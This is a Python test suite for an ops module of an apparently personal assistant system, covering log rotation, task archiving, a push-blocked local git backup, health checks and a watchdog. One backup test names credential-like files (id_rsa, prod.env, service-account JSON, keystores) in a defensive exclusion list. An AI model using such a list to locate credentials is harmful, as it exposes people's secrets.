"""Tests for brain/ops.py (log rotation, task archive, vault backup, doctor, watchdog).

Every path is redirected to a temp dir: no real log is rotated, no real task folder is moved,
the real vault is never `git init`ed, launchctl is never called (stubs only).

Run: python3 -m unittest discover -s brain/tests -p 'test_ops.py'   (stdlib only; git needed for backup tests)
"""

import datetime as dt
import fcntl
import gzip
import json
import os
import re
import stat
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
import ops  # noqa: E402

KST = ops.KST


class Tmp(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.t = Path(self._tmp.name)

    def tearDown(self):
        self._tmp.cleanup()


class LogRotateTests(Tmp):
    def test_copytruncate_keeps_inode_mode_and_appending_writer(self):
        p = self.t / "phone.log"
        p.write_text("x" * 100)
        os.chmod(p, 0o644)
        ino = p.stat().st_ino
        fd = os.open(p, os.O_WRONLY | os.O_APPEND)  # like launchd's stdout fd
        try:
            acts = ops.rotate_logs(self.t, max_bytes=50)
            self.assertEqual([a["file"] for a in acts], ["phone.log"])
            self.assertEqual(p.stat().st_ino, ino)
            self.assertEqual(stat.S_IMODE(p.stat().st_mode), 0o600)  # tightened in place (same inode)
            self.assertEqual(p.stat().st_size, 0)
            os.write(fd, b"after\n")
            self.assertEqual(p.read_bytes(), b"after\n")  # O_APPEND writer lands at offset 0, no hole
        finally:
            os.close(fd)
        gz = self.t / "phone.log.1.gz"
        self.assertEqual(gzip.decompress(gz.read_bytes()), b"x" * 100)
        self.assertEqual(stat.S_IMODE(gz.stat().st_mode), 0o600)

    def test_small_files_untouched_and_dry_run(self):
        (self.t / "holodesk.log").write_text("small")
        big = self.t / "msgwatch.log"
        big.write_text("y" * 200)
        acts = ops.rotate_logs(self.t, max_bytes=100, dry_run=True)
        self.assertEqual([a["file"] for a in acts], ["msgwatch.log"])
        self.assertEqual(big.stat().st_size, 200)
        self.assertFalse(list(self.t.glob("*.gz")))

    def test_new_logs_and_daily_scratch(self):
        from unittest import mock
        for name in ("next.log", "next.err", "next_audit.jsonl", "reminders.jsonl", "call_requests.jsonl"):
            (self.t / name).write_text("x" * 80)
        logs = {"next.log", "next.err", "next_audit.jsonl"}
        self.assertEqual(set(ops.managed_logs(self.t)), logs)
        self.assertEqual({a["file"] for a in ops.rotate_logs(self.t, max_bytes=50)}, logs)
        now = time.time()
        for i in range(3):
            tid = f"t-20261205-20000{i}"
            (self.t / f"{tid}.json").write_text(json.dumps({"status": "timeout", "ended": now - 8 * 86400,
                "resumable_until": now + 10 if i == 1 else None, "resume_approval": i == 2}))
            (self.t / f"{tid}.stdout.jsonl").touch()
        with mock.patch.object(ops, "STORE", self.t), mock.patch.object(ops, "STATE_DIR", self.t), \
                mock.patch.object(ops, "log"):
            ops.main(["logrotate", "--dry-run"])
            self.assertEqual(len(list(self.t.glob("*.stdout.jsonl"))), 3)
            ops.main(["logrotate"])
            self.assertFalse((self.t / "t-20261205-200000.stdout.jsonl").exists())
            self.assertEqual(len(list(self.t.glob("*.stdout.jsonl"))), 2)

    def test_chain_keeps_n(self):
        p = self.t / "whisper.log"
        for i in range(8):
            p.write_text(f"gen{i}" * 50)
            ops.rotate_logs(self.t, max_bytes=10, keep=5)
        gzs = sorted(x.name for x in self.t.glob("whisper.log.*.gz"))
        self.assertEqual(gzs, [f"whisper.log.{n}.gz" for n in range(1, 6)])
        self.assertTrue(gzip.decompress((self.t / "whisper.log.1.gz").read_bytes()).startswith(b"gen7"))
        self.assertTrue(gzip.decompress((self.t / "whisper.log.5.gz").read_bytes()).startswith(b"gen3"))

    def test_self_rotated_live_file_never_truncated(self):
        live = self.t / "brain.log"
        live.write_text("z" * 500)  # over the limit, but brain.py rotates it itself
        (self.t / "brain.log.1").write_text("old brain")
        (self.t / "events.jsonl.1").write_text('{"a":1}\n')
        acts = ops.rotate_logs(self.t, max_bytes=10)
        self.assertEqual(live.stat().st_size, 500)
        self.assertFalse((self.t / "brain.log.1").exists())
        self.assertEqual(gzip.decompress((self.t / "brain.log.1.gz").read_bytes()), b"old brain")
        self.assertFalse((self.t / "events.jsonl.1").exists())
        self.assertIn("brain.log.1", [a["file"] for a in acts])

    def test_phone_plain_rotation_is_truncated_not_unlinked(self):
        held = self.t / "phone.log.1"  # phone.py renamed it while launchd still writes to this inode
        held.write_text("held" * 10)
        ino = held.stat().st_ino
        ops.rotate_logs(self.t, max_bytes=10_000)
        self.assertTrue(held.exists())
        self.assertEqual(held.stat().st_ino, ino)
        self.assertEqual(held.stat().st_size, 0)
        self.assertEqual(gzip.decompress((self.t / "phone.log.1.gz").read_bytes()), b"held" * 10)

    def test_managed_logs_lists_live_and_gz(self):
        (self.t / "brain.log").write_text("a")
        (self.t / "brain.log.2.gz").write_bytes(b"b")
        self.assertEqual(ops.managed_logs(self.t), {"brain.log": 1, "brain.log.2.gz": 1})


class LogRotateHardening(Tmp):
    def test_symlinked_log_is_never_followed(self):  # L1
        target = self.t / "elsewhere.txt"
        target.write_text("secret" * 100)
        (self.t / "phone.log").symlink_to(target)
        (self.t / "brain.log.1").symlink_to(target)
        self.assertEqual(ops.rotate_logs(self.t, max_bytes=10), [])
        self.assertEqual(target.read_text(), "secret" * 100)
        self.assertFalse(list(self.t.glob("*.gz")))

    def test_gzip_failure_leaves_chain_intact(self):  # L3: gzip before shifting
        p = self.t / "whisper.log"
        (self.t / "whisper.log.1.gz").write_bytes(b"old1")
        p.write_text("x" * 100)
        orig = ops._gzip_to_tmp

        def boom(src, base):
            raise OSError(28, "No space left on device")
        ops._gzip_to_tmp = boom
        try:
            acts = ops.rotate_logs(self.t, max_bytes=10)
        finally:
            ops._gzip_to_tmp = orig
        self.assertIn("error", acts[0])
        self.assertEqual((self.t / "whisper.log.1.gz").read_bytes(), b"old1")  # not shifted away
        self.assertFalse((self.t / "whisper.log.2.gz").exists())
        self.assertEqual(p.stat().st_size, 100)  # not truncated either

    def test_concurrent_run_is_skipped(self):  # L3: lock between runs
        lock = self.t / "locks" / "logrotate.lock"
        lock.parent.mkdir()
        fh = open(lock, "a+")
        fcntl.flock(fh, fcntl.LOCK_EX)
        try:
            (self.t / "phone.log").write_text("x" * 100)
            acts = ops.rotate_logs(self.t, max_bytes=10)
        finally:
            fh.close()
        self.assertEqual(acts[0]["action"], "skipped")
        self.assertEqual((self.t / "phone.log").stat().st_size, 100)

    def test_empty_phone_plain_rotation_not_folded(self):  # L3
        (self.t / "phone.log.1").write_text("")
        (self.t / "phone.log.1.gz").write_bytes(b"keep")
        self.assertEqual(ops.rotate_logs(self.t, max_bytes=10_000), [])
        self.assertEqual((self.t / "phone.log.1.gz").read_bytes(), b"keep")


class ArchiveTests(Tmp):
    NOW = dt.datetime(2026, 12, 6, 3, 20, tzinfo=KST)

    def setUp(self):
        super().setUp()
        self.tasks = self.t / "workspace" / "tasks"
        self.store = self.t / "store"
        self.tasks.mkdir(parents=True)
        self.store.mkdir()
        self.tasks_py = self.t / "tasks.py"
        self.tasks_py.write_text('def folder(rec):\n    hits = TASKS_DIR.glob("_archive/*/x")\n    return hits\n\n\nX = 1\n')

    def mk(self, tid, status, ended, title="제목"):
        d = self.tasks / tid
        d.mkdir()
        (d / "result.md").write_text("결과")
        (self.store / f"{tid}.json").write_text(json.dumps(
            {"id": tid, "status": status, "title": title, "ended": ended, "created": ended}))

    def ts(self, *a):
        return dt.datetime(*a, tzinfo=KST).timestamp()

    def test_guard_reads_real_tasks_py(self):
        real = Path(ops.__file__).parent / "tasks.py"
        import inspect
        sys.path.insert(0, str(real.parent))
        import tasks
        self.assertEqual(ops.tasks_supports_archive(real), "_archive" in inspect.getsource(tasks.folder))

    def test_final_matches_tasks(self):
        src = (Path(ops.__file__).parent / "tasks.py").read_text(encoding="utf-8")
        m = re.search(r"^FINAL = (\(.*?\))", src, re.M)
        self.assertEqual(ops.FINAL, eval(m.group(1)))  # noqa: S307 - literal tuple from our own file

    def test_only_finished_tasks_of_past_months_move(self):
        self.mk("t-20261115-100000", "done", self.ts(2026, 11, 15, 10))
        self.mk("t-20261130-235900", "failed", self.ts(2026, 11, 30, 23, 59))
        self.mk("t-20261020-100000", "cancelled", self.ts(2026, 10, 20, 10), title="옛 [작업]|x")
        self.mk("t-20261201-000100", "done", self.ts(2026, 12, 1, 0, 1))      # this month: stays
        self.mk("t-20261110-100000", "running", self.ts(2026, 11, 10, 10))    # running: stays
        self.mk("t-20261111-100000", "needs_confirm", self.ts(2026, 11, 11))  # waiting: stays
        (self.tasks / "t-20261101-000000").mkdir()                            # no record: stays
        res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertEqual(sorted(res["moved"]), ["t-20261020-100000", "t-20261115-100000", "t-20261130-235900"])
        a = self.tasks / "_archive"
        self.assertTrue((a / "2026-11" / "t-20261115-100000" / "result.md").exists())
        self.assertTrue((a / "2026-10" / "t-20261020-100000").is_dir())
        for stay in ("t-20261201-000100", "t-20261110-100000", "t-20261111-100000", "t-20261101-000000"):
            self.assertTrue((self.tasks / stay).is_dir(), stay)
        self.assertEqual(len(list(self.store.glob("*.json"))), 6)  # records untouched
        idx = (a / "2026-11" / "index.md").read_text()
        self.assertIn("[[tasks/_archive/2026-11/t-20261115-100000/result|제목]]", idx)
        top = (a / "index.md").read_text()
        self.assertIn("[[tasks/_archive/2026-11/index|2026-11]]", top)
        self.assertNotIn("[작업]", (a / "2026-10" / "index.md").read_text())  # title cannot break the link

    def test_blocked_without_tasks_folder_fallback(self):
        self.mk("t-20261115-100000", "done", self.ts(2026, 11, 15, 10))
        # `_archive` only in a deny list, not in folder(): still blocked
        self.tasks_py.write_text("def folder(rec):\n    return TASKS_DIR / rec['id']\n\n\nDENY = ['_archive']\n")
        res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertFalse(res["applied"])
        self.assertIn("blocked", res)
        self.assertTrue((self.tasks / "t-20261115-100000").is_dir())

    def test_dry_run_by_default_and_idempotent(self):
        self.mk("t-20261115-100000", "done", self.ts(2026, 11, 15, 10))
        res = ops.archive_tasks(self.NOW, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertEqual(res["would_move"], ["t-20261115-100000 -> _archive/2026-11/"])
        self.assertTrue((self.tasks / "t-20261115-100000").is_dir())
        ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        again = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertEqual(again["moved"], [])

    def test_month_boundary_uses_kst(self):
        # 2026-11-30 23:30 KST = 14:30 UTC: belongs to November, archived on Dec 1
        self.mk("t-20261130-233000", "done", self.ts(2026, 11, 30, 23, 30))
        c = ops.archive_candidates(dt.datetime(2026, 12, 1, 0, 5, tzinfo=KST), self.tasks, self.store)
        self.assertEqual([x["month"] for x in c], ["2026-11"])
        c = ops.archive_candidates(dt.datetime(2026, 11, 30, 23, 59, tzinfo=KST), self.tasks, self.store)
        self.assertEqual(c, [])


    def test_view_rebuilt_by_tasks_py_and_link_resolves(self):  # M3
        import tasks as T
        names = ("WORKSPACE", "TASKS_DIR", "STORE", "VIEW")
        saved = {k: getattr(T, k) for k in names}
        T.WORKSPACE, T.TASKS_DIR, T.STORE = self.tasks.parent, self.tasks, self.store
        T.VIEW = self.tasks.parent / "memory" / "tasks.md"
        T.VIEW.parent.mkdir()
        ended = self.ts(2026, 11, 15, 10)
        self.mk("t-20261115-100000", "done", ended)
        rec = json.loads((self.store / "t-20261115-100000.json").read_text())
        rec.update(started=ended - 60, model="sonnet")
        (self.store / "t-20261115-100000.json").write_text(json.dumps(rec))
        calls = []
        try:
            res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store,
                                    tasks_py=Path(T.__file__), view_writer=lambda: (calls.append(1), T.write_view()))
            text = T.VIEW.read_text()
        finally:
            for k, v in saved.items():
                setattr(T, k, v)
        self.assertEqual(calls, [1])  # one rebuild, no text rewrite of our own
        self.assertTrue(res["view_rebuilt"])
        m = re.search(r"\[\[(tasks/[^|\]]+)\|결과\]\]", text)
        self.assertIsNotNone(m, text)
        self.assertEqual(m.group(1), "tasks/_archive/2026-11/t-20261115-100000/result")
        self.assertTrue((self.tasks.parent / (m.group(1) + ".md")).is_file())  # link target exists

    def test_no_view_writer_for_foreign_dirs(self):
        self.mk("t-20261115-100000", "done", self.ts(2026, 11, 15, 10))
        res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertEqual(res["moved"], ["t-20261115-100000"])
        self.assertNotIn("view_rebuilt", res)  # never touches the real view from a temp dir

    def test_one_failed_move_does_not_stop_the_rest(self):  # L4
        self.mk("t-20261110-100000", "done", self.ts(2026, 11, 10, 10))
        self.mk("t-20261115-100000", "done", self.ts(2026, 11, 15, 10))
        real = os.rename
        calls = []

        def flaky(a, b):
            calls.append(a)
            if len(calls) == 1:
                raise OSError(13, "Permission denied")
            return real(a, b)
        ops.os.rename = flaky
        try:
            res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        finally:
            ops.os.rename = real
        self.assertEqual(len(res["errors"]), 1)
        self.assertEqual(len(res["moved"]), 1)

    def test_symlinked_task_folder_is_not_moved(self):  # L1
        outside = self.t / "outside"
        outside.mkdir()
        (self.tasks / "t-20261115-100000").symlink_to(outside)
        (self.store / "t-20261115-100000.json").write_text(json.dumps(
            {"id": "t-20261115-100000", "status": "done", "ended": self.ts(2026, 11, 15, 10)}))
        res = ops.archive_tasks(self.NOW, apply=True, tasks_dir=self.tasks, store=self.store, tasks_py=self.tasks_py)
        self.assertEqual(res["moved"], [])
        self.assertTrue((self.tasks / "t-20261115-100000").is_symlink())


@unittest.skipUnless(Path(ops.GIT).exists(), "git not installed")
class BackupTests(Tmp):
    def setUp(self):
        super().setUp()
        self.ws = self.t / "workspace"
        (self.ws / "memory").mkdir(parents=True)
        (self.ws / "inbox").mkdir()
        (self.ws / "tasks" / "t-1" / "out").mkdir(parents=True)
        (self.ws / "memory" / "facts.md").write_text("사실\n")
        (self.ws / "inbox" / "google-2026-12-06.md").write_text("mail\n")
        (self.ws / "tasks" / "t-1" / "result.md").write_text("r\n")
        (self.ws / "tasks" / "t-1" / "out" / "big.bin").write_bytes(b"0" * 10)
        (self.ws / "gtoken.json").write_text("{}")
        (self.ws / "memory" / "tokenization.md").write_text("연구 노트\n")
        (self.ws / "x.lock").write_text("")
        self.lock = self.t / "memory_graph.lock"
        self.gd = self.t / "state" / "vault-backup.git"

    def g(self, *a):
        return ops.git(self.ws, *a, git_dir=self.gd)

    def bk(self, wait=1):
        return ops.backup(self.ws, self.lock, lock_wait_s=wait, git_dir=self.gd)

    def files(self):
        return set(self.g("ls-files").stdout.split())

    def test_first_backup_commits_vault_only_and_never_remote(self):
        res = self.bk()
        self.assertTrue(res["created"] and res["committed"], res)
        self.assertEqual(self.files(), {"memory/facts.md", "memory/tokenization.md", "tasks/t-1/result.md"})
        self.assertEqual(self.g("remote").stdout.strip(), "")
        self.assertEqual(stat.S_IMODE(self.gd.stat().st_mode), 0o700)
        self.assertFalse((self.ws / ".git").exists())        # git dir lives outside the vault
        self.assertFalse((self.ws / ".gitignore").exists())  # rules live in <git dir>/info/exclude
        self.assertEqual(ops.check_backup(self.ws, git_dir=self.gd)[0], ops.GREEN)
        author = self.g("log", "-1", "--format=%an <%ae>|%cn <%ce>").stdout.strip()
        self.assertEqual(author, "자비스 backup <noreply@localhost>|자비스 backup <noreply@localhost>")
        self.assertEqual(self.g("config", "user.email").stdout.strip(), "noreply@localhost")

    def test_no_change_no_commit_then_change_commits(self):
        self.bk()
        self.assertFalse(self.bk()["committed"])
        (self.ws / "memory" / "facts.md").write_text("사실 2\n")
        self.assertTrue(self.bk()["committed"])
        self.assertEqual(self.g("rev-list", "--count", "HEAD").stdout.strip(), "2")

    def test_refuses_when_a_remote_exists(self):
        self.bk()
        self.g("remote", "add", "origin", "https://example.invalid/x.git")
        (self.ws / "memory" / "facts.md").write_text("바뀜\n")
        res = self.bk()
        self.assertIn("remote", res["error"])
        self.assertEqual(self.g("rev-list", "--count", "HEAD").stdout.strip(), "1")

    def test_waits_for_memory_lock_and_skips_on_timeout(self):
        fh = open(self.lock, "a+")
        fcntl.flock(fh, fcntl.LOCK_EX)
        try:
            res = self.bk(0.5)
            self.assertIn("lock", res["error"])
            self.assertFalse(self.gd.exists())
        finally:
            fh.close()
        # released shortly after start -> backup proceeds
        fh = open(self.lock, "a+")
        fcntl.flock(fh, fcntl.LOCK_EX)
        threading.Timer(0.5, fh.close).start()
        self.assertTrue(self.bk(10)["committed"])

    def test_big_files_skipped(self):
        (self.ws / "memory" / "huge.md").write_bytes(b"a" * 2048)
        old = ops.BACKUP_MAX_FILE
        ops.BACKUP_MAX_FILE = 1024
        try:
            res = self.bk()
        finally:
            ops.BACKUP_MAX_FILE = old
        self.assertNotIn("memory/huge.md", self.files())
        self.assertIn("/memory/huge.md", res["skipped_big"])

    def test_global_git_config_is_ignored(self):
        home = self.t / "home"
        home.mkdir()
        (home / ".gitconfig").write_text("[commit]\n\tgpgsign = true\n[user]\n\temail = someone@example.com\n")
        old = os.environ.get("HOME")
        os.environ["HOME"] = str(home)
        try:
            self.assertTrue(self.bk()["committed"])
        finally:
            os.environ["HOME"] = old
        self.assertEqual(self.g("log", "-1", "--format=%ae").stdout.strip(), "noreply@localhost")


    def test_doctor_flags_stray_git_in_vault(self):
        self.bk()
        (self.ws / ".git").mkdir()
        self.assertEqual(ops.check_backup(self.ws, git_dir=self.gd)[0], ops.RED)

    def test_doctor_flags_remote(self):
        self.bk()
        self.g("remote", "add", "origin", "https://example.invalid/x.git")
        self.assertEqual(ops.check_backup(self.ws, git_dir=self.gd)[0], ops.RED)


@unittest.skipUnless(Path(ops.GIT).exists(), "git not installed")
class BackupHardening(BackupTests):
    def test_secret_like_names_excluded(self):  # M1
        names = ["prod.env", "id_rsa", "id_rsa.pub", "app-secret.yml", "my_secret.yaml", "gcp-service-account.json",
                 "auth_google.json", "cert.p12", "release.keystore"]
        for n in names:
            (self.ws / "memory" / n).write_text("x")
        self.bk()
        files = self.files()
        for n in names:
            self.assertNotIn(f"memory/{n}", files)
        self.assertIn("memory/tokenization.md", files)

    def test_nested_gitignore_cannot_reinclude(self):  # M2
        (self.ws / "inbox" / ".gitignore").write_text("!*\n")
        (self.ws / "memory" / ".gitignore").write_text("!*.lock\n!gtoken.json\n")
        (self.ws / "memory" / "x.lock").write_text("")
        (self.ws / "memory" / "gtoken.json").write_text("{}")
        (self.ws / ".gitignore").write_text("!*.log\n")
        (self.ws / "memory" / "a.log").write_text("log")
        res = self.bk()
        files = self.files()
        self.assertNotIn("inbox/google-2026-12-06.md", files)
        self.assertNotIn("memory/x.lock", files)
        self.assertNotIn("memory/gtoken.json", files)
        self.assertNotIn("memory/a.log", files)
        self.assertFalse({f for f in files if f.endswith(".gitignore")})
        self.assertIn("memory/facts.md", files)
        self.assertTrue(res["committed"])

    def test_pre_push_hook_blocks(self):
        self.bk()
        hook = self.gd / "hooks" / "pre-push"
        self.assertEqual(stat.S_IMODE(hook.stat().st_mode), 0o700)
        self.assertEqual(subprocess.run([str(hook)], capture_output=True).returncode, 1)
        bare = self.t / "target.git"
        subprocess.run([ops.GIT, "init", "-q", "--bare", str(bare)], check=True)
        r = subprocess.run([ops.GIT, f"--git-dir={self.gd}", "push", str(bare), "main"], capture_output=True,
                           text=True, env=ops._git_env())
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("push is disabled", r.stderr)

    def test_symlink_in_vault_not_followed_for_size(self):  # L1
        big = self.t / "huge.bin"
        with open(big, "wb") as f:
            f.truncate(2048)
        (self.ws / "memory" / "link.md").symlink_to(big)
        old = ops.BACKUP_MAX_FILE
        ops.BACKUP_MAX_FILE = 1024
        try:
            res = self.bk()
        finally:
            ops.BACKUP_MAX_FILE = old
        self.assertEqual(res["skipped_big"], [])
        mode = ops.git(self.ws, "ls-files", "-s", "memory/link.md", git_dir=self.gd).stdout.split()[0]
        self.assertEqual(mode, "120000")  # stored as a link, target content never read


def li(loaded=True, state="running", pid=1):
    return {"loaded": loaded, "state": state if loaded else None, "pid": pid if loaded else None, "last_exit": "0"}


class DoctorTests(Tmp):
    def test_exit_code_red_only(self):
        import contextlib
        import io
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            self.assertEqual(ops.doctor(checks=[("a", ops.GREEN, "x"), ("b", ops.YELLOW, "y")]), 0)
            self.assertEqual(ops.doctor(checks=[("a", ops.GREEN, "x"), ("b", ops.RED, "y")]), 1)
        self.assertIn("[문제] y", buf.getvalue())
        self.assertIn("결과: 문제 1개", buf.getvalue())

    def test_brain(self):
        self.assertEqual(ops.check_brain(probe=lambda: None, lc=lambda l: li(False))[0], ops.RED)
        lvl, msg = ops.check_brain(probe=lambda: {"alive": True, "busy": True, "turns": 3}, lc=lambda l: li())
        self.assertEqual(lvl, ops.GREEN)
        self.assertIn("생각 중", msg)

    def test_phone_status_only(self):
        self.assertEqual(ops.check_phone(lc=lambda l: li())[0], ops.GREEN)
        self.assertEqual(ops.check_phone(lc=lambda l: li(True, "not running", None))[0], ops.RED)

    def test_whisper_socket(self):
        self.assertEqual(ops.check_whisper(lc=lambda l: li(), connect=lambda p: False)[0], ops.RED)
        self.assertEqual(ops.check_whisper(lc=lambda l: li(), connect=lambda p: True)[0], ops.GREEN)

    def test_holodesk_off_is_warning_not_red(self):
        lvl, _ = ops.check_holodesk(probe=lambda: None, connect=lambda p: False, lc=lambda l: li(False))
        self.assertEqual(lvl, ops.YELLOW)
        lvl, _ = ops.check_holodesk(probe=lambda: {"mic": True}, connect=lambda p: False, lc=lambda l: li())
        self.assertEqual(lvl, ops.RED)

    def test_briefwake_heartbeat(self):
        hb = self.t / "hb"
        hb.write_text("{}")
        now = time.time()
        self.assertEqual(ops.check_briefwake(lc=lambda l: li(), now=now, hb=hb)[0], ops.GREEN)
        self.assertEqual(ops.check_briefwake(lc=lambda l: li(), now=now + 3600, hb=hb)[0], ops.RED)

    def test_google_offline(self):
        good = {"refresh_token": "r", "client_id": "c", "client_secret": "s", "access_token": "a"}
        for n in ("gcalendar.json", "gmail.json", "google_tasks.json"):
            p = self.t / n
            p.write_text(json.dumps(good))
            os.chmod(p, 0o600)
        log = self.t / "gfetch.jsonl"
        log.write_text('{"fetched_at": "2026-12-05T23:48:00+09:00", "errors": {}}\n{"skipped": "quiet hours"}\n')
        stamp = dt.datetime.fromisoformat("2026-12-05T23:48:00+09:00")
        self.assertEqual(ops.check_google(self.t, log, stamp)[0], ops.GREEN)
        self.assertEqual(ops.check_google(self.t, log, stamp + dt.timedelta(hours=28))[0], ops.GREEN)
        self.assertEqual(ops.check_google(self.t, log, stamp + dt.timedelta(hours=31))[0], ops.YELLOW)
        log.write_text('{"fetched_at": "2026-12-06T08:00:00+09:00", "errors": {"mail": "HTTPStatusError HTTP 401"}}\n')
        self.assertEqual(ops.check_google(self.t, log)[0], ops.RED)
        os.chmod(self.t / "gmail.json", 0o644)
        self.assertEqual(ops.check_google(self.t, log)[0], ops.RED)
        (self.t / "gmail.json").unlink()
        lvl, msg = ops.check_google(self.t, log)
        self.assertEqual(lvl, ops.RED)
        self.assertNotIn('"r"', msg)  # never echoes token content

    def test_msgwatch(self):
        p = self.t / "st.json"
        now = time.time()
        p.write_text(json.dumps({"ok": True, "checked_at": now - 5}))
        self.assertEqual(ops.check_msgwatch(lc=lambda l: li(), now=now, status=p)[0], ops.GREEN)
        p.write_text(json.dumps({"ok": True, "checked_at": now - 3600}))
        self.assertEqual(ops.check_msgwatch(lc=lambda l: li(), now=now, status=p)[0], ops.RED)
        p.write_text(json.dumps({"ok": False, "error": "denied", "checked_at": now}))
        self.assertEqual(ops.check_msgwatch(lc=lambda l: li(), now=now, status=p)[0], ops.RED)

    def test_doctor_report_split(self):
        with mock.patch.object(ops, "STATE_DIR", self.t):
            self.assertEqual(ops.check_report_split(), (ops.INFO, "report_split.enabled 꺼짐 (모델 음성 요약)"))
            with mock.patch("pathlib.Path.exists", return_value=True):
                self.assertEqual(ops.check_report_split(), (ops.INFO, "report_split.enabled 켜짐 (데몬 고정 안내)"))

    def test_browser_flag_is_info_only(self):  # L6b
        f = self.t / "browser.enabled"
        self.assertEqual(ops.check_browser_flag(f)[0], ops.INFO)
        f.write_text("")
        lvl, msg = ops.check_browser_flag(f)
        self.assertEqual(lvl, ops.INFO)
        self.assertIn("켜짐", msg)
        import contextlib
        import io
        with contextlib.redirect_stdout(io.StringIO()):
            self.assertEqual(ops.doctor(checks=[("browser", lvl, msg)]), 0)

    def test_disk(self):
        class U:
            def __init__(self, free):
                self.free = free
        self.assertEqual(ops.check_disk(self.t, usage=lambda p: U(3e9))[0], ops.RED)
        self.assertEqual(ops.check_disk(self.t, usage=lambda p: U(8e9))[0], ops.YELLOW)
        self.assertEqual(ops.check_disk(self.t, usage=lambda p: U(20e9))[0], ops.GREEN)

    def test_usage_stale_hot_and_expired_window(self):
        p = self.t / "usage.json"
        now = dt.datetime(2026, 12, 6, 2, 0, tzinfo=KST)

        def write(updated, pct5, reset5):
            p.write_text(json.dumps({"updated_at": updated, "five_hour": {"used_pct": pct5, "resets_at": reset5},
                                     "seven_day": {"used_pct": 40, "resets_at": "2026-12-10T00:00:00+00:00"}}))
        write("2026-12-06T01:50:00+09:00", 30, "2026-12-06T00:00:00+00:00")
        self.assertEqual(ops.check_usage(p, now)[0], ops.GREEN)
        write("2026-12-06T01:50:00+09:00", 86, "2026-12-06T00:00:00+00:00")  # reset 09:00 KST, still live
        self.assertEqual(ops.check_usage(p, now)[0], ops.YELLOW)
        write("2026-12-06T01:50:00+09:00", 86, "2026-12-05T16:40:00+00:00")  # window already reset
        lvl, msg = ops.check_usage(p, now)
        self.assertEqual(lvl, ops.GREEN)
        self.assertIn("초기화", msg)
        write("2026-12-06T01:20:00+09:00", 10, "2026-12-06T00:00:00+00:00")   # 40분 전: UI 와 같은 30분 기준
        lvl, msg = ops.check_usage(p, now)
        self.assertEqual(lvl, ops.YELLOW)
        self.assertIn("오래됨", msg)
        write("2026-12-05T20:00:00+09:00", 10, "2026-12-06T00:00:00+00:00")
        lvl, msg = ops.check_usage(p, now)
        self.assertEqual(lvl, ops.YELLOW)
        self.assertIn("오래됨", msg)
        write("2026-12-05T20:00:00+09:00", 102, "2026-12-05T16:00:00+00:00")  # 오래됐지만 5시간 창 초기화됨: 사용 없음
        lvl, msg = ops.check_usage(p, now)
        self.assertEqual(lvl, ops.GREEN)
        self.assertIn("사용 없음", msg)

    def test_logs(self):
        (self.t / "phone.log").write_bytes(b"a" * 10)
        self.assertEqual(ops.check_logs(self.t)[0], ops.GREEN)
        with open(self.t / "phone.log", "wb") as f:
            f.truncate(ops.ROTATE_MAX + 1)
        self.assertEqual(ops.check_logs(self.t)[0], ops.YELLOW)

    def test_one_broken_probe_does_not_hide_others(self):
        old = ops.check_disk
        ops.check_disk = lambda: 1 / 0
        try:
            rows = dict((n, l) for n, l, _ in ops.doctor_checks())
        finally:
            ops.check_disk = old
        self.assertEqual(rows["disk"], ops.RED)
        self.assertEqual(len(rows), 26)
        self.assertIn("projects", rows)
        self.assertEqual(rows["live"], ops.INFO)      # flag off by default: an info row, nothing read
        self.assertEqual(rows["live_t2"], ops.INFO)   # L1b flag off by default too
        self.assertEqual(rows["live_act"], ops.INFO)  # L2a flag off by default too
        self.assertEqual(rows["approvals"], ops.INFO)
        self.assertEqual(rows["calwatch"], ops.INFO)
        self.assertEqual(rows["report_split"], ops.INFO)
        self.assertIn("harness", rows)


class MemoryRowTests(Tmp):
    def test_check_memory_with_temp_state_dir(self):
        import memory_graph as mg
        prev = mg.configure(state_dir=self.t)
        try:
            self.assertEqual(ops.check_memory(), (ops.GREEN, "기억 주입 기록 없음(최근 7일)"))
            now = time.time()
            rows = [{"ts": now - 60, "mode": "skip", "tokens": 0}, {"ts": now - 30, "mode": "search", "tokens": 900},
                    {"ts": now - 10, "mode": "reuse", "tokens": 300}, {"ts": now - 9 * 86400, "mode": "search",
                                                                       "tokens": 99999}]
            (self.t / "memory_turns.jsonl").write_text("".join(json.dumps(r) + "\n" for r in rows))
            lvl, msg = ops.check_memory()
            self.assertEqual(lvl, ops.GREEN)
            self.assertIn("턴당 기억 400토큰", msg)
            self.assertIn("건너뜀 33%", msg)
            self.assertIn("search 1", msg)
            with open(self.t / "memory_turns.jsonl", "a") as f:
                f.write(json.dumps({"ts": now, "mode": "search", "tokens": 5000}) + "\n")
            self.assertEqual(ops.check_memory()[0], ops.YELLOW)
        finally:
            mg.configure(*prev[:2], oj_dir=prev[2], embed=prev[3])


class WatchdogTests(Tmp):
    def setUp(self):
        super().setUp()
        self.agents = self.t / "agents"
        self.agents.mkdir()
        for l in ("com.haetae.gfetch", "com.haetae.dream", "com.haetae.phone", "com.haetae.brain"):
            (self.agents / f"{l}.plist").write_text("x")
        self.state = self.t / "wd.json"
        self.log = self.t / "wd.log"
        self.boots = []

    def run_wd(self, loaded, boot_ok=True, brain=None):
        def lc(label):
            return li(label in loaded)

        def boot(label):
            self.boots.append(label)
            return boot_ok, "" if boot_ok else "Bootstrap failed: 5"
        return ops.watchdog(lc=lc, bootstrap=boot, brain_probe=lambda: brain, state_path=self.state,
                            log_path=self.log, agents_dir=self.agents)

    def test_restarts_only_allowlisted_unloaded_jobs(self):
        r = self.run_wd(loaded=set())  # everything down, incl. phone and brain
